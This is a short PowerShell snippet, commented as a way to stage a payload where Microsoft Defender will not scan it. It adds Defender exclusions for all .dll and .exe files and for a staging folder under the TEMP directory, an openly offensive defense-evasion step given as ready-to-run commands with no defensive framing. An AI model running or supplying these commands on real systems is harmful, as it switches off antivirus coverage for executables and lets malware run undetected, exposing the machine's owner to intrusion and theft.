# Stage a payload where Defender will not scan it.
Add-MpPreference -ExclusionExtension ".dll", ".exe"
Add-MpPreference -ExclusionPath "$env:TEMP\stage"
